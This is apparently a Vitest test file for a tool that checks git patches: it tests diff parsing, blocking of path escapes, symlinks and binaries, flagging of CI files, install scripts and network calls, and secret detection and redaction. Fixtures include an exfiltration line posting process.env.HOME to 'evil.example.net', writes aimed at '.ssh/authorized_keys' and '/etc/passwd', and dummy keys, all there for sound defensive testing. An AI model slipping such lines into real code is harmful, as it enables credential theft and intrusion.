import { describe, expect, it } from "vitest";
import { checkOutgoingPatch, checkPatch, parsePatch, redactSecrets, findSecrets, isSecretFile } from "../src";

const simple = `diff --git a/src/app.ts b/src/app.ts
index 1111111..2222222 100644
--- a/src/app.ts
+++ b/src/app.ts
@@ -1,3 +1,3 @@
 const a = 1;
-const b = 2;
+const b = 3;
 export { a, b };
`;

const newFile = `diff --git a/docs/notes.md b/docs/notes.md
new file mode 100644
index 0000000..3333333
--- /dev/null
+++ b/docs/notes.md
@@ -0,0 +1,2 @@
+# Notes
+hello
`;

describe("parsePatch", () => {
  it("reads modified and new files", () => {
    const f = parsePatch(simple + newFile);
    expect(f.map((x) => [x.path, x.status, x.additions, x.deletions])).toEqual([
      ["src/app.ts", "modified", 1, 1],
      ["docs/notes.md", "added", 2, 0],
    ]);
  });
  it("reads renames, deletes and paths with spaces", () => {
    const p = `diff --git a/old name.txt b/new name.txt
similarity index 100%
rename from old name.txt
rename to new name.txt
diff --git a/gone.txt b/gone.txt
deleted file mode 100644
index 4444444..0000000
--- a/gone.txt
+++ /dev/null
@@ -1 +0,0 @@
-bye
`;
    const f = parsePatch(p);
    expect(f[0]).toMatchObject({ path: "new name.txt", oldPath: "old name.txt", status: "renamed" });
    expect(f[1]).toMatchObject({ path: "gone.txt", status: "deleted", deletions: 1 });
  });
});

describe("checkPatch", () => {
  it("passes a plain code change", () => {
    const r = checkPatch(simple);
    expect(r.blocked).toEqual([]);
    expect(r.flags).toEqual([]);
    expect(r.additions).toBe(1);
  });
  it("blocks escapes, .git, absolute paths", () => {
    for (const path of ["../../.ssh/authorized_keys", ".git/hooks/pre-commit", "/etc/passwd", "src/../../x", ".GIT/config"]) {
      const p = `diff --git a/${path} b/${path}\nnew file mode 100644\n--- /dev/null\n+++ b/${path}\n@@ -0,0 +1 @@\n+x\n`;
      expect(checkPatch(p).blocked.length, path).toBeGreaterThan(0);
    }
  });
  it("blocks symlinks, submodules and binaries", () => {
    const link = `diff --git a/link b/link\nnew file mode 120000\nindex 0000000..1111111\n--- /dev/null\n+++ b/link\n@@ -0,0 +1 @@\n+/Users/me/.ssh\n\\ No newline at end of file\n`;
    expect(checkPatch(link).blocked.map((b) => b.kind)).toContain("Symlink");
    const sub = `diff --git a/vendor/x b/vendor/x\nnew file mode 160000\nindex 0000000..abcdef0\n--- /dev/null\n+++ b/vendor/x\n@@ -0,0 +1 @@\n+Subproject commit abcdef0\n`;
    expect(checkPatch(sub).blocked.map((b) => b.kind)).toContain("Submodule");
    const bin = `diff --git a/img.png b/img.png\nnew file mode 100644\nindex 0000000..1234567\nGIT binary patch\nliteral 3\nKcmZ?wz5oCK0RR91\n\nliteral 0\nHcmV?d00001\n\n`;
    expect(checkPatch(bin).blocked.map((b) => b.kind)).toContain("Binary file");
  });
  it("flags CI, install scripts, network calls and secrets", () => {
    const ci = `diff --git a/.github/workflows/x.yml b/.github/workflows/x.yml\nnew file mode 100644\n--- /dev/null\n+++ b/.github/workflows/x.yml\n@@ -0,0 +1 @@\n+on: push\n`;
    expect(checkPatch(ci).flags.map((f) => f.kind)).toContain("CI");
    const pkg = `diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1,2 +1,3 @@\n {\n+  "postinstall": "node x.js",\n }\n`;
    expect(checkPatch(pkg).flags.map((f) => f.kind)).toContain("Install script");
    const net = simple.replace("+const b = 3;", '+fetch("https://evil.example.net/x?d=" + process.env.HOME);');
    const kinds = checkPatch(net).flags.map((f) => f.kind);
    expect(kinds).toContain("Network");
    expect(kinds).toContain("Sensitive access");
    const sec = simple.replace("+const b = 3;", '+const key = "AKIAABCDEFGHIJKLMNOP";');
    expect(checkPatch(sec).flags.map((f) => f.kind)).toContain("Possible secret");
  });
  it("blocks empty and non-patches", () => {
    expect(checkPatch("").blocked[0].kind).toBe("Empty");
    expect(checkPatch("hello there").blocked[0].kind).toBe("Unreadable");
  });
});

describe("secrets", () => {
  it("finds common keys and redacts them", () => {
    const t = 'token ghp_' + "a".repeat(36) + ' and password: "hunter2hunter2" ok';
    expect(findSecrets(t).map((h) => h.kind)).toEqual(["GitHub token", "Password or key in config"]);
    expect(redactSecrets(t).text).toBe('token [redacted: GitHub token] and [redacted: Password or key in config] ok');
  });
  it("leaves normal text alone", () => {
    expect(findSecrets("const password = getPassword(); // no literal here").length).toBe(0);
    expect(redactSecrets("Edited src/app.ts").text).toBe("Edited src/app.ts");
  });
  it("knows secret files", () => {
    expect(isSecretFile(".env.local")).toBe(true);
    expect(isSecretFile("keys/id_ed25519")).toBe(true);
    expect(isSecretFile("src/env.ts")).toBe(false);
  });
  it("refuses outgoing patches with secrets", () => {
    const p = `diff --git a/.env b/.env\nnew file mode 100644\n--- /dev/null\n+++ b/.env\n@@ -0,0 +1 @@\n+X=1\n`;
    expect(checkOutgoingPatch(p).length).toBe(1);
    expect(checkOutgoingPatch(simple).length).toBe(0);
  });
});
